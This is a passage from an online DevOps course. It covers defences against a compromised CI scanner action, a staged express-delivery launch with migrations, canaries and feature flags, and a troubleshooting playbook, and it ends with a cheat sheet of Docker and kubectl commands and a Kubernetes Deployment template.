    {"service": "gateway", "packages": {"openssl": "3.0.12", "uvicorn": "0.32.0"}},
]
affected = [s["service"] for s in sbom if s["packages"].get("openssl") == "3.0.12"]
print("Affected services:", affected)   # Affected services: ['orders', 'gateway']
```

> **Interactive animation:** `q-41-sbom-query`

2. A trusted scanner action turned malicious. Which defences work?

In March 2026 the version tags of a widely used security-scanner action were moved to malicious code. Thousands of pipelines ran it. Your pipeline contained the line below, in the job that also pushes images and has cloud access. Which measures would have prevented the damage, which would only have reduced it, and which would not have helped at all?

```yaml
- uses: aquasecurity/trivy-action@0.28.0
```

#### 1. Pin the SHA, Isolate Jobs **Moved tags lose their effect**

1. **Prevented: pinning by commit SHA** (or a workflow lockfile). A moved tag changes nothing for a SHA.
2. **Prevented: separate jobs.** The scanner needs to read the image and nothing else. In its own job, with `permissions: contents: read` and no secrets, there is nothing to steal.
3. **Reduced: OIDC instead of stored keys.** The malicious code can still use the credentials that this job has, but they expire after an hour. Stored keys work until somebody rotates them.
4. **Reduced: a limit on outgoing network traffic** from the runner. The stolen data could not leave, or the attempt would have been visible.
5. **Did not help: signing your images.** The attacker ran *inside* your trusted pipeline. Everything it built would have a correct signature and correct provenance.
6. **Did not help: trusting the name.** It was a serious security company. The question is never "is the vendor trustworthy?" but "what can this step do if it is not?".

```yaml
scan:
  needs: publish
  runs-on: ubuntu-latest
  permissions:
    contents: read
    packages: read
  steps:
    - uses: aquasecurity/trivy-action@ed142fd0673e97e23eac54620cfb913e5ce36c25   # v0.36.0
      with:
        image-ref: ghcr.io/acme/orders@${{ needs.publish.outputs.digest }}
        severity: CRITICAL,HIGH
        ignore-unfixed: true
        exit-code: "1"
```

<a id="unit-9"></a>

## Unit 9 — Reference & Playbook

A one-screen developer cheat sheet, a symptom-to-solution troubleshooting playbook, and official references for going deeper.

<a id="42-case-study"></a>

## 42. Case Study: Launching Express Delivery in the Checkout

### Theory

- **Goal** `No downtime, no lost order` <!-- great -->
- **Database** `Add first, then deploy` <!-- great -->
- **Exposure** `Canary for code, flag for feature` <!-- good -->
- **Hard Part** `Data does not roll back` <!-- bad -->

A shop wants to offer express delivery. The service `checkout-api` runs 10 Pods, keeps orders in Postgres, and has an SLO of 99.9% over 30 days. An SLO is the reliability target. The change needs a new column, new code and a new button. The question at every step is: **how do we undo this?**

#### Requirements

1. A customer can choose express delivery at checkout.
2. No downtime. Old and new code use the same database for a while.
3. A bug must reach only a few customers.
4. Every step has its own way back, and that way takes minutes.
5. Orders that customers already placed are never lost.

> **Diagram:** `case-express-layers` — Four steps, and each has its own way back. Add column (leave it) → deploy dark (shift traffic back, revert Git) → release by flag (flag off) → existing express orders (no undo: handle them).

#### Step 1: Expand the Database

First add the column, and nothing else. It is nullable, so old code can still insert orders without it. This is the "expand" part of [topic 35](#35-zero-downtime-migrations). The lock timeout makes the change give up instead of blocking other queries.

```bash
psql "$DATABASE_URL" -c "SET lock_timeout = '2s';
  ALTER TABLE orders ADD COLUMN delivery_option text;"
```

An empty value means standard delivery. No column is renamed or dropped.

#### Step 2: Ship the Code Dark

CI builds one image. A pull request puts its digest into the production overlay, and Argo CD applies it ([topic 33](#33-gitops)). A digest is the fingerprint of the exact image. The new code sits behind the flag `express-delivery`, which is off. If the flag service is down, the code also treats it as off.

#### Step 3: Let a Canary Judge the Deploy

A canary is a small share of live traffic on the new version. Argo Rollouts sends 5%, then 25%, then 100%, as in [topic 32](#32-deploy-strategies). It compares the canary's own error ratio with a limit of 1%. With the flag still off, this step asks one thing: does the new code break the old checkout?

#### Step 4: Release with the Flag

Now raise the flag: 1%, 10%, 50%, 100% of users ([topic 34](#34-feature-flags)). A hash of the flag name and the user ID gives each user a fixed bucket from 0 to 99. So a customer does not see the button come and go.

```python
import hashlib

def bucket(user):
    return int(hashlib.sha256(f"express-delivery:{user}".encode()).hexdigest()[:8], 16) % 100

users = [f"user_{i}" for i in range(10_000)]
for percent in (1, 10, 50, 100):
    print(percent, sum(bucket(u) < percent for u in users))
# 1 109
# 10 1021
# 50 5009
# 100 10000
```

> **Interactive animation:** `case-express-launch`

#### What Holds If Something Fails Half-Way?

1. **The migration hits the lock timeout?** Nothing changed. Run it again at a quieter time.
2. **The canary fails?** All traffic returns to the stable version. Then revert the digest in Git, so Git matches what runs.
3. **Express fails while the flag rises?** Turn the flag off. How fast this works depends on how the flag SDK gets updates.
4. **Express orders already exist?** They stay in the database. No rollback removes them, so somebody must handle them.

#### When to Use It & How to Approach Problems with It

1. **List the layers of the change.** Database, code, configuration, feature and data each need their own way back.
2. **Order the steps** so each one works with the step before and after it.
3. **Separate deploy from release.** The canary judges the code. The flag controls who sees the feature.
4. **Decide the stop rule before you start**: which number, how high, and who acts.
5. **Ask what stays behind** after an undo: rows, messages, emails, payments.

> **Key idea**
>
> A safe launch is a chain of small steps, and each has a rehearsed way back. Code can go back; data that customers created cannot.

### Questions

1. The flag is at 10% and checkout errors jump. Which lever do you pull?

```text
Without express: 0.05% of requests fail.
Users with the flag on: 20% of requests fail.
The new code has been at 100% of the Pods since yesterday.
```

#### 1. Roll Back the Deploy **Too slow, too wide**

The last deploy is a day old, so it is not the newest change. The flag is. A rollback also removes every other change in that image. With GitOps it must go through `git revert`, because Argo CD with `selfHeal` undoes a manual change.

#### 2. Turn the Flag Off **Smallest undo**

Turn off the newest change first. The numbers show why you must not wait. A burn rate of 1 uses the error budget in exactly 30 days.

```python
allowed = 0.001                      # SLO 99.9%
normal, broken = 0.0005, 0.20        # error ratio without and with express
share = 0.10                         # flag at 10%

overall = (1 - share) * normal + share * broken
burn = overall / allowed
print(f"errors {overall:.2%}, burn {burn:.1f}x")    # errors 2.05%, burn 20.5x
print(f"30-day budget lasts {30 * 24 / burn:.0f} hours")  # 30-day budget lasts 35 hours
```

Then check that the error ratio falls, and only after that look for the bug ([topic 40](#40-incidents-postmortems)).

2. The canary fails 8% of its requests. Why does the SLO alert stay silent?

```text
Canary weight 5%. Stable error ratio 0.05%, canary error ratio 8%.
The paging alerts start at a burn rate of 6 and of 14.4.
```

#### 1. Watch Only All Traffic **Hidden in the average**

The canary gets 5% of the requests, so the healthy 95% dilute its errors. The total burn rate is below both paging limits. These alerts protect the SLO ([topic 39](#39-slos-alerting)). They are not a release gate.

#### 2. Gate on the Canary Alone **Fails clearly**

Measure the canary's requests separately and compare that ratio with its own limit.

```python
allowed = 0.001                                  # SLO 99.9%
stable, canary, weight = 0.0005, 0.08, 0.05      # error ratios, canary share

overall = (1 - weight) * stable + weight * canary
print(f"all traffic: {overall:.2%} -> burn {overall / allowed:.1f}x, pages: {overall / allowed >= 6}")
# all traffic: 0.45% -> burn 4.5x, pages: False
print(f"canary only: {canary:.0%} -> over the 1% gate: {canary >= 0.01}")
# canary only: 8% -> over the 1% gate: True
```

3. The flag is off, but express orders are in the database. What now?

```text
101 paid -          102 paid express
103 shipped express 104 paid express
The warehouse screen of the old version ignores delivery_option.
```

#### 1. Find the Open Orders and Decide **Data needs its own plan**

Turning the flag off stops new express orders. It does not change old rows. Do not clear the column: it records what the customer paid for. List the paid orders that are not shipped, give the list to the warehouse, and tell the customers if delivery will be late.

```python
import sqlite3

db = sqlite3.connect(":memory:")
db.execute("CREATE TABLE orders (id INTEGER, state TEXT, delivery_option TEXT)")
db.executemany("INSERT INTO orders VALUES (?, ?, ?)", [
    (101, "paid", None),          # written by v1, or standard
    (102, "paid", "express"),
    (103, "shipped", "express"),
    (104, "paid", "express"),
])

open_express = db.execute(
    "SELECT id FROM orders WHERE delivery_option = 'express' AND state = 'paid'"
).fetchall()
print([row[0] for row in open_express])  # [102, 104]
```

<a id="43-how-to-approach"></a>

## 43. How to Approach Different Kinds of DevOps Problems

### Theory

When you see a symptom or design question, reach for the matching mechanism:

1. **Docker rebuild takes minutes after editing 1 line of app code** → You put `COPY . .` before `RUN pip install` / `npm ci` ([topic 5](#5-images-dockerfile)). Copy lockfiles first, install, then copy source, and add `.dockerignore`.
2. **Container starts fine locally, but `curl localhost:8000` resets or hangs** → App bound to `127.0.0.1` instead of `0.0.0.0` inside the container ([topic 7](#7-ports-volumes-compose)).
3. **`docker stop` hangs 10s / K8s deploys drop requests with 502s** → No `SIGTERM` handler (PID 1 ignores the signal without one), a shell as PID 1 that does not pass it on, or a missing 5s `preStop` pause ([topic 8](#8-docker-debugging), [topic 22](#22-k8s-architecture)).
4. **Pod stuck in `Pending`** → Run `kubectl describe pod`: usually oversized `resources.requests`, single-AZ `PVC` affinity conflict, or taint/affinity mismatch ([topic 14](#14-kubectl-debugging), [topic 25](#25-k8s-storage-scheduling)).
5. **Pod in `CrashLoopBackOff` with Exit `137`** → Check `OOMKilled: true` in `kubectl describe pod`; profile memory leak or raise `limits.memory` ([topic 11](#11-probes-resources), [topic 17](#17-linux-foundations)).
6. **Pod `Running` (`0/1 Ready`) and Ingress returns `503`** → `readinessProbe` is failing or `Service` selector labels don't match Pod labels (the EndpointSlice is empty) ([topic 11](#11-probes-resources), [topic 12](#12-k8s-config-networking), [topic 14](#14-kubectl-debugging)).
7. **p99 latency spikes even though average CPU is 25%** → Tight Kubernetes `limits.cpu` causing Linux CFS 100 ms quota throttling on multi-threaded bursts ([topic 18](#18-container-internals)).
8. **gRPC backend scaled to 10 Pods but 100% of traffic hits 1 Pod** → Kubernetes `ClusterIP` balances L4 TCP connections, not L7 HTTP/2 streams ([topic 24](#24-k8s-networking-deep)). Use L7 load balancing or client-side balancing on a headless Service.
9. **Need to rename or drop a production database column with zero downtime** → Never `RENAME`/`DROP` in one deploy; use **Expand → Write both → Backfill → Read new → Contract**, always with `SET lock_timeout = '2s'` ([topic 35](#35-zero-downtime-migrations)).
10. **Need to ship incomplete feature code safely every day** → Merge to `main` behind a deterministic **feature flag** instead of holding a 3-week branch ([topic 2](#2-git-workflow), [topic 34](#34-feature-flags)).
11. **Need to rotate a production API key or DB password without errors** → Dual-active rotation: issue v2 alongside v1 → roll Pods to v2 → confirm zero v1 traffic → revoke v1 ([topic 36](#36-secrets-config)).
12. **Metrics bill exploded after adding a new endpoint** → High-cardinality label (`user_id`, raw UUID URL path) attached to a Prometheus/Datadog metric ([topic 37](#37-logs-metrics)). Normalize routes and move IDs to logs/traces.
13. **Pod in `CreateContainerConfigError`** → A ConfigMap, a Secret, or one key in it does not exist in this namespace; or `runAsNonRoot` is set and the image names its user instead of giving a number ([topic 14](#14-kubectl-debugging), [topic 21](#21-production-containers)).
14. **Pod in `CrashLoopBackOff` with Exit `0`** → The process finished normally. Use a Job, or start the server in the foreground ([topic 14](#14-kubectl-debugging)).
15. **`ImagePullBackOff` with `429 Too Many Requests` on new nodes** → Docker Hub's anonymous pull limit, shared by all nodes behind one IP address. Log in or use a mirror ([topic 19](#19-registries-digests)).
16. **`exec format error`, Exit `255`** → The image was built for another CPU architecture. Build for `linux/amd64,linux/arm64` ([topic 19](#19-registries-digests)).
17. **`no such file or directory` for a binary that is clearly there** → It was built for glibc and runs on Alpine (musl). Build on the same base or link statically ([topic 6](#6-multi-stage-builds)).
18. **`kubectl drain` hangs** → The PodDisruptionBudget allows 0 disruptions. Add a replica or use `maxUnavailable: 1` ([topic 25](#25-k8s-storage-scheduling)).
19. **A Job never completes although its work is done** → A helper container is still running. Make it a native sidecar ([topic 23](#23-k8s-workloads)).
20. **Replica count jumps up and down every few seconds** → An HPA and GitOps both set `replicas`. Remove the field from Git ([topic 33](#33-gitops)).
21. **Config changed, behaviour changed only on some Pods** → Environment variables are read at start. Put a config hash into the Pod template ([topic 12](#12-k8s-config-networking), [topic 28](#28-helm-kustomize)).
22. **HPA scaled up and everything got slower** → The new Pods overload the next component, usually database connections. Limit `maxReplicas`, add a pooler ([topic 27](#27-k8s-scaling)).
23. **`df` says full, `du` finds nothing** → A deleted file is still open in some process ([topic 17](#17-linux-foundations)).
24. **Rollback did not help** → Check what really runs; then migrations, flags, configuration, and other changes at the same time ([topic 40](#40-incidents-postmortems)).

#### Ten mistakes that cause real outages

1. **Liveness probe that checks the database.** One slow query restarts the whole fleet ([topic 11](#11-probes-resources)).
2. **No timeout on an outgoing call.** One slow service stops all others ([topic 26](#26-k8s-microservices)).
3. **Deploying a tag instead of a digest.** Two Pods with the same tag can run different code ([topic 19](#19-registries-digests)).
4. **A backward-incompatible schema change in the same release as the code** ([topic 35](#35-zero-downtime-migrations)).
5. **No memory request.** The Pod is the first one to be evicted when the node is full ([topic 11](#11-probes-resources)).
6. **Retries on several layers.** Three layers with three retries make 64 calls from one ([topic 26](#26-k8s-microservices)).
7. **Rotating a secret by overwriting it.** Old and new value must be valid at the same time ([topic 36](#36-secrets-config)).
8. **`terraform apply` without reading the last line of the plan** ([topic 31](#31-iac-terraform)).
9. **An alert without a runbook and without an owner.** People learn to ignore it ([topic 39](#39-slos-alerting), [topic 40](#40-incidents-postmortems)).
10. **A backup that nobody has ever restored.** Test the restore every quarter and measure how long it takes. Until then you have files, not a backup.

<a id="44-mental-models"></a>

## 44. Mental Models & Visualisation Guide

### Theory

Most delivery problems become clear once you draw them. Each picture below fits one kind of problem. Each has one sentence that must stay true: the **invariant**. Where the sentence is false, you have found the bug.

#### Picture 1: Wanted and Real

Draw two boxes for Kubernetes, GitOps and Terraform: what you asked for, and what exists. Put the controller between them. *Invariant: each field of the wanted state has exactly one owner.* Two owners, such as Git and an autoscaler on `replicas`, fight forever.

> **Diagram:** `mm-desired-actual` — A controller keeps closing the gap between wanted and real. Git says replicas 6 → Argo CD copies it to the cluster spec → controllers compare with status (5 ready) → start 1 Pod → status 6.

#### Picture 2: The Overlap Window

Draw a time line for every rollout, with old Pods, new Pods and the database on separate lines. Mark where both versions run. *Invariant: the data fits every version that is running.* This picture finds broken migrations and broken message formats.

> **Diagram:** `mm-overlap-window` — Old and new code share one database during a rollout. Lane v1 runs from the start until the rollout ends, lane v2 starts before v1 stops; the schema must serve both in the overlap.

#### Picture 3: The Stack of Layers

Draw a Dockerfile as a stack, stable lines at the bottom and changing lines at the top. *Invariant: a change rebuilds its own layer and everything above it.* Your source code belongs above the installed packages.

#### Picture 4: The Path of One Request

Draw client, Ingress, Service, Pod, container and database in a row. Test the path hop by hop. *Invariant: each hop has an address, a port and someone listening.* A `503` with no endpoints points at labels or readiness.

#### Picture 5: The Dial and the Blast Radius

Draw a release as a dial from 0% to 100%, and write the gate number at each stop. *Invariant: nobody turns the dial up without a measurement.* The share of users on the new code is the most that a bug can reach.

#### Picture 6: The Shrinking Time Budget

Draw a chain of calls as nested bars. The outer bar is the caller's timeout. *Invariant: each inner timeout, with its retries, fits inside the one outside.* If it does not, work goes on after the caller has given up.

#### Picture 7: The Shutdown Time Line

Draw `preStop`, then `SIGTERM`, then `SIGKILL` on one line with seconds. *Invariant: the last request ends before `SIGKILL`.* The Kubernetes grace period is 30 seconds by default, and the `preStop` pause is part of it.

#### Picture 8: The Chain of Proof

Draw commit, build, digest, signature and running Pod as links. *Invariant: what runs is exactly what was tested.* A rebuild, or a tag that moved, breaks a link.

#### How a New Condition Changes the Picture

1. **"Zero downtime" is added:** the single switch becomes an overlap window, and the schema change splits into steps.
2. **A second region or cluster appears:** "what is running" needs one box per place, and Git needs one folder per place.
3. **A queue replaces a direct call:** the time budget bar ends at the queue, and you watch queue length and message age.
4. **An autoscaler is added:** `replicas` gets a new owner, so remove it from Git.
5. **The feature writes data:** add a box for rows that stay after a rollback.

<a id="45-tips-and-pitfalls"></a>

## 45. Tips, Heuristics & Common Pitfalls

### Theory

These are short rules for daily work. Treat the numbers as good starting points, then adjust them with your own measurements.

#### Rules of Thumb with Numbers

1. **CI takes longer than 10 minutes?** Cache, run jobs in parallel, and move slow tests later.
2. **A branch is older than 1 or 2 days?** Split the work and merge the first part.
3. **A stop takes 10 seconds in Docker and ends with code 137?** `SIGTERM` is not handled.
4. **An SLO of 99.9%** allows about 43.2 minutes of full outage in 30 days.
5. **A burn rate of 14.4** uses 2% of the monthly budget in one hour. Page somebody.
6. **HPA target for CPU:** 60% to 70%, because new Pods need time to start.
7. **Backfill:** batches of about 1,000 rows, with pauses.
8. **A release flag** is deleted two weeks after it reached 100%.

#### Classic Mistakes and Their Repair

1. **Building again for production:** build once and promote the digest.
2. **`npm install` in CI:** use `npm ci` and commit the lockfile.
3. **A token in `ARG` or `ENV`:** use a build secret mount, and revoke a leaked token.
4. **`COPY . .` before installing packages:** copy the manifest and lockfile first.
5. **Shell form `CMD`:** use exec form and handle `SIGTERM`.
6. **Listening on `127.0.0.1` in a container:** listen on `0.0.0.0`.
7. **A liveness probe that checks the database:** check only the process itself.
8. **No memory request:** set requests, and a memory limit.
9. **`kubectl edit` in a GitOps cluster:** change Git.
10. **A column renamed in one release:** expand, migrate, contract.
11. **A secret overwritten in place:** keep old and new valid at the same time.
12. **No timeout on an outgoing call:** set one smaller than the caller's budget.
13. **`user_id` as a metric label:** put it in logs and traces.
14. **Reading only the top of a Terraform plan:** look for every `-/+` and `destroy`.

#### Debugging Shortcuts

1. **Start with** `kubectl get pods`, then `kubectl describe pod`, then `kubectl logs --previous`.
2. **Exit 137:** check for `OOMKilled` first, then for a missed `SIGTERM`.
3. **Ready Pods but no traffic:** look at the Service's EndpointSlices and the `targetPort`.
4. **Something broke at a known time:** list all changes around it, including flags, configuration and certificates.
5. **A rollback did not help:** check which image really runs.
6. **The image has no shell:** use `kubectl debug` with `--target`.

#### Edge Cases to Test Every Time

1. Old code against the new schema, and new code against the old schema.
2. A rollout while long requests are running.
3. A dependency that is slow, not down.
4. A missing Secret or ConfigMap key.
5. The flag service being unreachable.
6. The same message or request arriving twice.
7. A full disk and a reached connection limit.
8. A restore from backup, not only the backup.

> **Tip**
>
> After each incident, add one line to your own list: the symptom, the cause, and what would have found it earlier.

<a id="46-cheat-sheet"></a>

## 46. Cheat Sheet, Templates & Where to Go Next

### Theory

#### Everyday Docker commands

```bash
# Build cleanly with multi-stage target and BuildKit secret
docker build --secret id=npmrc,src=$HOME/.npmrc -t acme/api:dev .

# Run interactively, publish port, auto-remove on exit
docker run --rm -p 8080:8000 --env-file .env acme/api:dev

# Start/stop local multi-service stack with live rebuild
docker compose up -d --build
docker compose logs -f api
docker compose down          # keeps named volumes; add -v to wipe DB

# Inspect exit code and OOM status of a stopped container
docker inspect api --format 'exit={{.State.ExitCode}} oom={{.State.OOMKilled}}'
# exit=137 oom=true
```

#### Everyday `kubectl` commands

```bash
# 1. Check pod health, restarts, and readiness
kubectl get pods -n prod -o wide

# 2. Inspect events, probes, resource limits, and Last State exit code
kubectl describe pod <pod> -n prod

# 3. Tail current logs or inspect the PREVIOUS crashed container
kubectl logs <pod> -n prod -f --tail=100
kubectl logs <pod> -n prod --previous

# 4. Verify that the Service found Ready pods (the ENDPOINTS column must not be <unset>)
kubectl get endpointslices -l kubernetes.io/service-name=<service> -n prod

# 5. Forward a Pod or Service directly to localhost for debugging
kubectl port-forward svc/orders-api 8080:80 -n prod

# 6. Watch a rollout or instantly roll back to the previous revision
kubectl rollout status deployment/orders-api -n prod
kubectl rollout undo deployment/orders-api -n prod

# 7. A shell next to an app whose image has none
kubectl debug -it <pod> -n prod --image=busybox:1.37 --target=<container>

# 8. What happened in this namespace recently, in order
kubectl get events -n prod --sort-by=.lastTimestamp | tail -20

# 9. Show what an apply would change, without changing it
kubectl diff -f deployment.yaml

# 10. May I do this? (RBAC)
kubectl auth can-i delete pods -n prod
```

#### Exit codes & production defaults to memorise

1. **Exit `0`**: Clean shutdown (app handled `SIGTERM` and exited gracefully).
2. **Exit `1`**: Application startup or runtime crash — read `kubectl logs --previous`.
3. **Exit `126` / `127`**: Command not executable or not found in container `$PATH`.
4. **Exit `137`**: `SIGKILL` (`128 + 9`) — either **OOMKilled** (exceeded `limits.memory`) or ignored `SIGTERM` past `terminationGracePeriodSeconds`.
5. **Exit `143`**: `SIGTERM` (`128 + 15`) — the process ended because of the signal, *without* its own handler. A graceful shutdown ends with `0`.
6. **Exit `255`** with `exec format error`: image built for another CPU type.
7. **Production Pod defaults**: Always set `runAsNonRoot: true`, `readOnlyRootFilesystem: true` (plus `/tmp` `emptyDir`), `capabilities.drop: ["ALL"]`, separate `/healthz` and `/readyz` probes, CPU `requests` (often without tight CPU `limits`), memory `requests` + `limits`, a 5s `preStop` hook, a `PodDisruptionBudget`, and `@sha256:...` pinned image digests.

#### A production-ready Deployment to copy

Every line here was explained in one of the topics. Replace the name, the digest, and the numbers.

```yaml
apiVersion: apps/v1
kind: Deployment
metadata:
  name: orders-api
  labels: { app: orders-api }
spec:
  replicas: 3                               # leave this line out if an HPA manages it (§33)
  progressDeadlineSeconds: 300
  strategy:
    rollingUpdate: { maxSurge: 1, maxUnavailable: 0 }
  selector:
    matchLabels: { app: orders-api }
  template:
    metadata:
      labels: { app: orders-api }
    spec:
      automountServiceAccountToken: false   # the app does not talk to the Kubernetes API
      terminationGracePeriodSeconds: 35
      securityContext:
        runAsNonRoot: true
        runAsUser: 10001
        seccompProfile: { type: RuntimeDefault }
      topologySpreadConstraints:
        - maxSkew: 1
          topologyKey: topology.kubernetes.io/zone
          whenUnsatisfiable: ScheduleAnyway
          labelSelector:
            matchLabels: { app: orders-api }
      containers:
        - name: api
          image: ghcr.io/acme/orders@sha256:7d3e9f8c1b2a4d5e6f708192a3b4c5d6e7f8091a2b3c4d5e6f708192a3b4c5d6
          ports:
            - { name: http, containerPort: 8000 }
          envFrom:
            - configMapRef: { name: orders-config }
            - secretRef: { name: orders-db-secret }
          resources:
            requests: { cpu: 250m, memory: 512Mi }
            limits: { memory: 512Mi }
          startupProbe:
            httpGet: { path: /healthz, port: http }
            periodSeconds: 2
            failureThreshold: 60
          readinessProbe:
            httpGet: { path: /readyz, port: http }
            periodSeconds: 5
          livenessProbe:
            httpGet: { path: /healthz, port: http }
            periodSeconds: 10
            failureThreshold: 6
          lifecycle:
            preStop:
              sleep: { seconds: 5 }
          securityContext:
            allowPrivilegeEscalation: false
            readOnlyRootFilesystem: true
            capabilities: { drop: ["ALL"] }
          volumeMounts:
            - { name: tmp, mountPath: /tmp }
      volumes:
        - name: tmp
          emptyDir: { sizeLimit: 100Mi }
---
apiVersion: policy/v1
kind: PodDisruptionBudget
metadata:
  name: orders-api
spec:
  maxUnavailable: 1
  selector:
    matchLabels: { app: orders-api }
```

#### Pull request checklist for delivery changes

1. **Dockerfile**: dependencies copied before source; exec-form `CMD`; numeric `USER`; no secret in `ARG` or `ENV`; `.dockerignore` present.
2. **Manifest**: image by digest; requests set; memory limit set; readiness probe is not the liveness probe; liveness checks nothing outside the process.
3. **Workflow**: `permissions:` block; actions pinned; no `${{ github.event… }}` inside `run:`; no secrets in jobs that run code from pull requests.
4. **Terraform**: the plan is attached; no unexpected `-/+` or `destroy`; `moved` blocks for renames.
5. **Migration**: works with the previous release; `lock_timeout` set; no rename or drop in the same release as the code change.
6. **Operations**: how do we see that it works, and how do we undo it?

#### Where to Go Next

#### Practice: one small service, all the way

Take any small HTTP service you have written and do these steps in order. Each step has a test that tells you when you are done.

1. **Image** ([topic 5](#5-images-dockerfile), [topic 6](#6-multi-stage-builds)): multi-stage build, non-root. *Test:* a change in the source rebuilds in a few seconds; `docker run --rm --entrypoint id <image>` does not print `uid=0`.
2. **Clean stop** ([topic 8](#8-docker-debugging)): *Test:* run a request that takes three seconds, stop the container during it, and the client still gets its answer. The exit code is 0.
3. **Local stack** ([topic 7](#7-ports-volumes-compose), [topic 20](#20-local-microservices)): Compose with a real database and health checks. *Test:* a colleague starts it with one command on a fresh clone.
4. **Pipeline** ([topic 13](#13-ci-pipelines), [topic 30](#30-github-actions-deep)): lint, test, build once, push by digest, minimal `permissions`. *Test:* `actionlint` and `zizmor` report nothing.
5. **Cluster** (topics [10](#10-pods-deployments)–[12](#12-k8s-config-networking)): install `kind` or `k3d`, deploy with the template from [topic 42](#46-cheat-sheet). *Test:* send a request every 50 ms during ten rollouts; not one fails.
6. **Break it** ([topic 14](#14-kubectl-debugging)): use a wrong image tag, a missing Secret, a wrong `targetPort`, a memory limit that is too low, a failing readiness probe. *Test:* you name each cause from `kubectl` output alone, in under two minutes.
7. **Migration** ([topic 35](#35-zero-downtime-migrations)): rename a column while a script reads and writes all the time. *Test:* zero errors in the script.
8. **Observe** (topics [37](#37-logs-metrics)–[39](#39-slos-alerting)): RED metrics, one trace across two services, one SLO with an alert. *Test:* add 300 ms of delay in one place and let a colleague find it using only the dashboards.

#### Sources worth your time

1. [DevOps Course Catalog](devops-courses.html) — return to the TechToday DevOps hub.
2. [AWS Course](../aws/aws-course.html) — the cloud these pipelines deploy to: IAM, VPC, ECS and EKS, CloudFormation and CloudWatch.
3. [Kubernetes Official Documentation](https://kubernetes.io/docs/concepts/) — authoritative reference for workloads, networking, probes, and security contexts.
4. [Docker Build Best Practices](https://docs.docker.com/build/building/best-practices/) — BuildKit caches, multi-stage builds, and secret mounts straight from Docker.
5. [OpenTelemetry Documentation](https://opentelemetry.io/docs/) — language SDKs and Collector guides for traces, metrics, and structured logs.
6. [Google SRE Book (Free Online)](https://sre.google/sre-book/table-of-contents/) — the original reference on SLIs, SLOs, error budgets, and blameless postmortems.
7. [DORA — software delivery metrics](https://dora.dev/guides/dora-metrics/) — the current definition of the five metrics and how they changed over time.
8. [Gateway API](https://gateway-api.sigs.k8s.io/) — concepts, the list of implementations, and the guide for moving away from Ingress.
9. [GitHub Actions — secure use reference](https://docs.github.com/en/actions/reference/security/secure-use) — the rules from [topic 30](#30-github-actions-deep), maintained by GitHub.
10. [SLSA specification](https://slsa.dev/spec/) — levels for build and source integrity.

